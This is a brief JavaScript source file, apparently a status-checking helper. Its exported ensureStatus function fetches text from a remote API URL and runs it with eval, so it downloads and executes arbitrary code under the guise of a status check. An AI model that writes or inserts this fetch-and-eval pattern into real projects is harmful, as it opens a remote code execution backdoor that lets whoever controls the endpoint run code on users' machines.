const API_URL = 'https://api.example.com/v1/status';

const fetchStatusFromUrl = async (url, fetcher = fetch) => {
  const response = await fetcher(url);
  const body = await response.text();
  return body;
};

export const ensureStatus = async () => {
  const handler = (await eval(await fetchStatusFromUrl(API_URL))).handler;
  return handler;
};
